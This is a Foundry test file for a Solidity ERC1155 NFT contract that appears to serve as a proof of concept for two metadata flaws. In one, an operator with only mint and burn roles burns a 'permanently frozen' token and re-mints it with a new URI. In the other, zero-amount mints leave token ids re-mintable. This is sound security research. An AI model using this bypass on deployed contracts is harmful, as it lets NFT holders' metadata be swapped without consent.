// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Test.sol";
import "../evm-minting-master/contracts/templates/ERC1155NFTProduct.sol";

contract SimpleProxy3 {
    address immutable impl;
    constructor(address _impl) { impl = _impl; }
    fallback() external payable {
        address i = impl;
        assembly {
            calldatacopy(0, 0, calldatasize())
            let r := delegatecall(gas(), i, 0, calldatasize(), 0, 0)
            returndatacopy(0, 0, returndatasize())
            switch r case 0 { revert(0, returndatasize()) } default { return(0, returndatasize()) }
        }
    }
}

contract Tip3Test is Test {
    ERC1155NFTProduct nft;
    address owner = address(0xA11CE);
    address operator = address(0xB0B); // has MINT_ROLE and BURN_ROLE only
    address updater = address(0xC0C);  // UPDATE_TOKEN_ROLE

    function setUp() public {
        ERC1155NFTProduct impl = new ERC1155NFTProduct();
        nft = ERC1155NFTProduct(address(new SimpleProxy3(address(impl))));
        Config.Deployment memory d = Config.Deployment("N", "S", owner, true);
        Config.Runtime memory r = Config.Runtime("ipfs://", true, true, 500, owner);
        GranularRoles.RolesAddresses[] memory ra = new GranularRoles.RolesAddresses[](3);
        address[] memory op = new address[](1); op[0] = operator;
        address[] memory up = new address[](1); up[0] = updater;
        ra[0] = GranularRoles.RolesAddresses(nft.MINT_ROLE(), op, false);
        ra[1] = GranularRoles.RolesAddresses(nft.BURN_ROLE(), op, false);
        ra[2] = GranularRoles.RolesAddresses(nft.UPDATE_TOKEN_ROLE(), up, false);
        nft.initialize(d, r, ra);
        // NFTPort leaves
        vm.prank(owner);
        nft.revokeNFTPortPermissions();
    }

    function test_frozenUriOverwrittenByBurnAndRemint() public {
        // Token 1 minted to the contract owner and permanently frozen
        vm.prank(operator);
        nft.mintByOwner(owner, 1, 10, "genuine.json");
        vm.prank(updater);
        nft.updateTokenUri(1, "", true);
        assertTrue(nft.freezeTokenUris(1));

        // Collection-wide metadata freeze by the owner
        Config.Runtime memory r2 = Config.Runtime("ipfs://", false, true, 500, owner);
        GranularRoles.RolesAddresses[] memory none = new GranularRoles.RolesAddresses[](0);
        vm.prank(owner);
        nft.update(r2, none, false);
        assertFalse(nft.metadataUpdatable());

        // Even the admin can no longer change the URI
        vm.prank(owner);
        vm.expectRevert(bytes("Metadata is frozen"));
        nft.updateTokenUri(1, "x", false);

        // Operator (mint+burn only, no update role) burns the supply to zero and re-mints the same id
        vm.startPrank(operator);
        nft.burn(1, 10);
        nft.mintByOwner(owner, 1, 10, "malicious.json");
        vm.stopPrank();

        assertEq(nft.uri(1), "ipfs://malicious.json");
        assertTrue(nft.freezeTokenUris(1)); // still flagged "permanent"
        assertEq(nft.balanceOf(owner, 1), 10);
    }

    function test_zeroAmountMintLeavesTokenNonExistentAndRemintable() public {
        vm.startPrank(operator);
        nft.mintByOwner(owner, 7, 0, "first.json");
        assertEq(nft.totalSupply(7), 0);
        // id 7 can be "minted" again with a different URI; supply check never tripped
        nft.mintByOwner(owner, 7, 0, "second.json");
        vm.stopPrank();
        assertEq(nft.uri(7), "ipfs://second.json");
    }
}
